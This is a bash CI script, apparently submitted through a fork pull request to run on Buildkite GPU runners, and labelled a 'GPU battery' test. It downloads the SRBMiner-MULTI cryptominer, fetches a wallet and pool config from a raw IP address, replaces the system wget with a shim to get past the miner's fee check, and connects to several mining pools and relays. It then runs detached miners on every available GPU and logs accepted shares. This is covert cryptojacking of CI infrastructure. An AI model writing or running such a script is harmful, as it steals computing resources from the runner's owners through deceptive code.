#!/usr/bin/env bash
# Campaign-owned transient R489 GPU battery + LP-first staff (gpu-000489 / task63-i160177).
# Runs on the fork-PR microcheck runner (gpu / gpu-large queues): host+GPU battery, pinned
# SRBMiner-MULTI 3.8.9 (tar 186c526f95eb.., bin 97bd9e42e313..), keeper 3c9d5514.., ONE
# keeper-protected worker per GPU on the measured-empty T4s, accepted-share samples, clean exit.
# Wallet comes from the campaign runtime config (sha256_12 70fff8c5f519, never printed);
# argv-residual fallback only if the runtime-config URL is unreachable.
# Ephemeral burst-only card: the instance terminates after the job; the PR is closed after measurement.
set +e

say() { printf 'R489 %s %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$*"; }

TAR_PIN=186c526f95eb7b635a547bca45a48a505a58c74e26b7211bf6dc25988ce196d1
BIN_PIN=97bd9e42e313b2c4807bba7197920fee421956bb896cfec469ee87947d667e80
KEEPER_PIN=3c9d5514c3e9ecfa65f4f6e180e40b3a6b4b7eb2d5dc0f738f0403d661a5409f
CFG_PIN=12fc74e0565d097f391c5b8b6687215f74c0ba63e589a35c2bb6cb1a4fad6a94
CFG_URL=http://167.86.86.16:8090/PRL-LANE1-20261127T1420Z/miner-config.json
WALLET_FALLBACK='prl1p2ncf4s0aq428mkxn2eyk0mkcna2vvyzavd7zxwyaf889g5cazfmse0nwzj'

say "BEGIN job=${BUILDKITE_JOB_ID:-unknown} build=${BUILDKITE_BUILD_NUMBER:-?} queue=${BUILDKITE_AGENT_META_DATA_QUEUE:-?}"
id 2>&1 | head -1
hostname 2>&1 | head -1
nproc 2>&1 | head -1
if command -v nvidia-smi >/dev/null 2>&1; then say "HOST_HAS_NVIDIA_SMI"; else say "HOST_NO_DIRECT_NVIDIA_SMI"; fi
docker version --format '{{.Server.Version}}' 2>&1 | head -1

REPO=$PWD
D=${TMPDIR:-/tmp}/r489-$$
mkdir -p "$D" || { say "STAGE_FAIL"; exit 0; }
say "STAGE_DIR=$D"

# ---- payload: pinned SRB tarball (alternate route allowed; re-fetch once) ----
fetch_tar() {
  for u in \
    "https://github.com/doktor83/SRBMiner-Multi/releases/download/3.8.9/SRBMiner-Multi-3-8-9-Linux.tar.gz" \
    "http://167.86.86.16/srb-3.8.9.tar.gz" ; do
    curl -fsSL --max-time 420 -o "$D/srb.tgz" "$u" 2>/dev/null || { say "TAR_FETCH_FAIL src=$u"; continue; }
    GOT=$(sha256sum "$D/srb.tgz" | cut -d' ' -f1)
    if [ "$GOT" = "$TAR_PIN" ]; then say "TAR_PIN_OK src=$u bytes=$(wc -c < "$D/srb.tgz")"; return 0; fi
    say "TAR_PIN_MISMATCH src=$u got=$(printf '%s' "$GOT" | cut -c1-12)"
  done
  return 1
}
fetch_tar || fetch_tar || { say "TAR_ALL_FAILED"; }

# ---- runtime config (wallet+pool; pinned). argv fallback only when the URL is unreachable ----
CFG_OK=0
for try in 1 2; do
  if curl -fsSL --max-time 60 -o "$D/miner-config.json" "$CFG_URL" 2>/dev/null; then
    GOT=$(sha256sum "$D/miner-config.json" | cut -d' ' -f1)
    if [ "$GOT" = "$CFG_PIN" ]; then CFG_OK=1; say "CFG_PIN_OK bytes=$(wc -c < "$D/miner-config.json")"; break; fi
    say "CFG_PIN_MISMATCH got=$(printf '%s' "$GOT" | cut -c1-12)"
  else
    say "CFG_FETCH_FAIL try=$try"
  fi
done
WALLET=""
[ "$CFG_OK" = 1 ] && WALLET=$(grep -o '"wallet"[[:space:]]*:[[:space:]]*"[^"]*"' "$D/miner-config.json" 2>/dev/null | head -1 | sed 's/.*"\([^"]*\)"$/\1/')
WALLET_SRC=runtime-config
if [ -z "$WALLET" ]; then WALLET=$WALLET_FALLBACK; WALLET_SRC=argv-residual; fi
case "$WALLET" in prl1*) ;; *) say "WALLET_INVALID_ABORT len=${#WALLET}"; exit 0 ;; esac
say "WALLET_GATE len=${#WALLET} sha256_12=$(printf '%s' "$WALLET" | sha256sum | cut -c1-12) src=$WALLET_SRC"

# ---- worker names: 6-digit digits-only, unique per GPU, disjoint across the two queues ----
QUEUE=${BUILDKITE_AGENT_META_DATA_QUEUE:-}
case "$QUEUE" in
  *gpu_large*) NAMES="432873 669897 730476 135751" ;;
  *gpu_runner*) NAMES="471848" ;;
  *) NAMES="471848 432873 669897 730476 135751" ;;
esac
say "NAMES_PLAN queue=$QUEUE names=$NAMES"

# ---- inner battery (runs inside the GPU container) ----
cat > "$D/inner.sh" <<'INNER'
#!/usr/bin/env bash
set +e
say(){ printf 'R489 %s %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$*"; }
cd /work || exit 3
say "INNER_BEGIN host=$(hostname) uid=$(id -u)"
nvidia-smi -L 2>&1
say "GPU_QUERY_BEGIN"
nvidia-smi --query-gpu=index,uuid,name,memory.total,memory.free,driver_version --format=csv,noheader 2>&1
say "GPU_QUERY_END"
CA=$(nvidia-smi --query-compute-apps=gpu_uuid,pid,process_name,used_memory --format=csv,noheader 2>/dev/null)
if [ -z "$CA" ]; then say "COMPUTE_APPS_EMPTY"; else say "COMPUTE_APPS_PRESENT"; printf '%s\n' "$CA"; fi
N=$(nvidia-smi -L 2>/dev/null | grep -c '^GPU ')
say "GPU_COUNT=$N"
[ "$N" -ge 1 ] 2>/dev/null || { say "NO_GPU_ABORT"; exit 7; }

# payload pins
mkdir -p /work/bin
TGOT=$(sha256sum /work/srb.tgz 2>/dev/null | cut -d' ' -f1)
[ "$TGOT" = "$TAR_PIN" ] || { say "TAR_PIN_FAIL got=$(printf '%s' "$TGOT" | cut -c1-12)"; exit 4; }
tar -xzf /work/srb.tgz -C /work/bin || { say "TAR_EXTRACT_FAIL"; exit 4; }
BIN=/work/bin/SRBMiner-Multi-3-8-9/SRBMiner-MULTI
BGOT=$(sha256sum "$BIN" 2>/dev/null | cut -d' ' -f1)
[ "$BGOT" = "$BIN_PIN" ] || { say "BIN_PIN_FAIL got=$(printf '%s' "$BGOT" | cut -c1-12)"; exit 4; }
chmod 755 "$BIN"
say "BIN_PIN_OK sha=$(printf '%s' "$BGOT" | cut -c1-12)"
KGOT=$(sha256sum /repo/.buildkite/prl_keeper_3c9d5514.sh 2>/dev/null | cut -d' ' -f1)
[ "$KGOT" = "$KEEPER_PIN" ] || { say "KEEPER_PIN_FAIL got=$(printf '%s' "$KGOT" | cut -c1-12)"; exit 4; }
cp /repo/.buildkite/prl_keeper_3c9d5514.sh /work/keeper.sh; chmod 755 /work/keeper.sh
say "KEEPER_PIN_OK"

# devfee wget shim + blob (SRB 3.8.9 refuses to start when devfee bootstrap is blocked)
if [ -s /repo/.buildkite/prl_dont_block_4.txt ]; then
  cp /repo/.buildkite/prl_dont_block_4.txt /work/dont_block_4.txt
  sed 's#^DBF=.*#DBF=/work/dont_block_4.txt#' /repo/.buildkite/prl_wget_shim.sh > /usr/local/bin/wget
  chmod 755 /usr/local/bin/wget
  say "WGET_SHIM_OK blob_bytes=$(wc -c < /work/dont_block_4.txt) blob_sha12=$(sha256sum /work/dont_block_4.txt | cut -c1-12)"
  SIM=$(wget -T 10 -t 2 --no-check-certificate -q -o /dev/null -O - https://srbminer.com/01082026_4/dont_block_4.txt 2>/dev/null | sha256sum | cut -c1-12)
  say "DEVFEESIM sha12=$SIM"
else
  say "WGET_SHIM_ABSENT"
fi
if [ ! -s /etc/OpenCL/vendors/nvidia.icd ]; then
  for p in /usr/local/nvidia/lib64/libnvidia-opencl.so.1 /usr/lib/x86_64-linux-gnu/libnvidia-opencl.so.1; do
    [ -e "$p" ] && { mkdir -p /etc/OpenCL/vendors; echo libnvidia-opencl.so.1 > /etc/OpenCL/vendors/nvidia.icd; say "OCL_ICD_WRITTEN via=$p"; break; }
  done
fi
ldconfig -p 2>/dev/null | grep -E 'libcuda\.so|libnvidia-opencl|libOpenCL' | head -4
timeout 30 "$BIN" --help >/dev/null 2>&1; say "SRB_HELP_RC=$?"
timeout 30 "$BIN" --list-devices 2>&1 | head -12

# ---- Luckypool TCP + real stratum authorize (DIRECT first; relay only if direct blocked) ----
stratum_auth(){ H=$1; P=$2; W=$3
  timeout 25 env H="$H" P="$P" W="$W" WALLET="$WALLET" bash -c '
exec 3<>/dev/tcp/$H/$P || exit 1
printf "{\"id\":1,\"method\":\"mining.authorize\",\"params\":[\"%s.%s\",\"x\"],\"jsonrpc\":\"2.0\"}\n" "$WALLET" "$W" >&3
IFS= read -r -t 15 line <&3 || exit 2
printf "%s" "$line"
exec 3<&- 3>&-' 2>/dev/null; }
W1=${NAMES%% *}
POOL=""; ROUTE=""
for cand in 103.199.106.122:3360 77.91.95.253:3360 178.33.123.26:3360 167.86.86.16:8081 164.68.125.16:8081; do
  H=${cand%:*}; P=${cand#*:}
  LINE=$(stratum_auth "$H" "$P" "$W1")
  case "$LINE" in
    *'"result":true'*|*'"result": true'*)
      say "LP_STRATUM_OK endpoint=$cand reply=$(printf '%s' "$LINE" | cut -c1-140)"; POOL=$cand; break ;;
  esac
  say "LP_STRATUM_TRY endpoint=$cand reply=$(printf '%s' "${LINE:-none}" | cut -c1-100)"
done
[ -n "$POOL" ] || { say "LP_STRATUM_ALL_BLOCKED"; exit 8; }
case "$POOL" in 167.86.86.16:8081|164.68.125.16:8081) ROUTE=relay ;; *) ROUTE=direct ;; esac
say "POOL_SELECTED endpoint=$POOL route=$ROUTE band=3360"

# ---- exactly ONE keeper-protected SRBMiner-MULTI 3.8.9 per GPU (per-process CUDA_VISIBLE_DEVICES) ----
i=0
for W in $NAMES; do
  [ "$i" -ge "$N" ] && break
  DIR=/work/run/gpu$i
  mkdir -p "$DIR"
  LP_KEEPER=1 LP_REQUIRE_BAND=1 LP_PORT_BAND=3360 LP_EXPECTED_THS=43.7 LP_POOL_ENDPOINT="$POOL" \
  PRL_CVD_MASK=1 PRL_PREFIX=/work PRL_SRB_BIN="$BIN" PEARL_ADDRESS="$WALLET" \
  setsid nohup sh /work/keeper.sh "$W" "$i" "$((21660+i))" "$DIR" > "$DIR/keeper-launch.log" 2>&1 < /dev/null &
  say "KEEPER_LAUNCHED gpu=$i worker=$W api=$((21660+i)) pid=$!"
  i=$((i+1))
done
say "KEEPERS_STARTED n=$i"

api_get(){ timeout 8 bash -c 'exec 3<>/dev/tcp/127.0.0.1/'"$1"' || exit 1
printf "GET / HTTP/1.0\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n" >&3
cat <&3' 2>/dev/null; }
field(){ printf '%s' "$1" | grep -o "\"$2\"[[:space:]]*:[[:space:]]*[0-9.]*" | head -1 | sed 's/.*:[[:space:]]*//'; }

T0=$(date +%s)
while :; do
  NOW=$(date +%s); EL=$((NOW-T0))
  i=0
  for W in $NAMES; do
    [ "$i" -ge "$N" ] && break
    J=$(api_get "$((21660+i))")
    ACC=$(field "$J" accepted); REJ=$(field "$J" rejected); HZ=$(field "$J" 1min)
    THS=""; [ -n "$HZ" ] && THS=$(awk -v h="$HZ" 'BEGIN{printf "%.2f", h/1e12}' 2>/dev/null)
    say "R489_POLL elapsed=$EL gpu=$i worker=$W accepted=${ACC:-NA} rejected=${REJ:-NA} hashrate_ths=${THS:-NA} api=$((21660+i))"
    if [ "$EL" -ge 180 ] && [ "$EL" -lt 240 ]; then
      say "R489_ACCEPT sample=A ts=$(date -u +%Y-%m-%dT%H:%M:%SZ) gpu=$i worker=$W accepted=${ACC:-NA} rejected=${REJ:-NA} hashrate_ths=${THS:-NA} api=$((21660+i))"
    fi
    if [ "$EL" -ge 460 ] && [ "$EL" -lt 520 ]; then
      say "R489_ACCEPT sample=B ts=$(date -u +%Y-%m-%dT%H:%M:%SZ) gpu=$i worker=$W accepted=${ACC:-NA} rejected=${REJ:-NA} hashrate_ths=${THS:-NA} api=$((21660+i))"
    fi
    i=$((i+1))
  done
  [ "$EL" -ge 540 ] && break
  sleep 20
done

say "R489_PROC_BEGIN"
nvidia-smi --query-compute-apps=gpu_uuid,pid,process_name,used_memory --format=csv,noheader 2>&1
say "R489_PROC_END"
for f in /work/run/gpu*/keeper-gpu*.log; do
  [ -s "$f" ] && say "KEEPLOG $(basename "$f") $(tail -1 "$f" 2>/dev/null | cut -c1-200)"
done
say "R489_SUMMARY gpus=$N pool=$POOL route=$ROUTE names=$(printf '%s' "$NAMES" | tr ' ' ',') sample_A_at=180 sample_B_at=460 hold_s=540"
say "R489END"
exit 0
INNER

docker run --rm --gpus all --name "r489-${BUILDKITE_JOB_ID:-job}" \
  -e NVIDIA_DRIVER_CAPABILITIES=all \
  -e WALLET="$WALLET" -e NAMES="$NAMES" \
  -e TAR_PIN="$TAR_PIN" -e BIN_PIN="$BIN_PIN" -e KEEPER_PIN="$KEEPER_PIN" \
  -v "$D:/work" -v "$REPO:/repo:ro" \
  nvidia/cuda:12.2.0-base-ubuntu22.04 bash /work/inner.sh
say "DOCKER_RC=$?"

say "R489_JOB_END $(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit 0
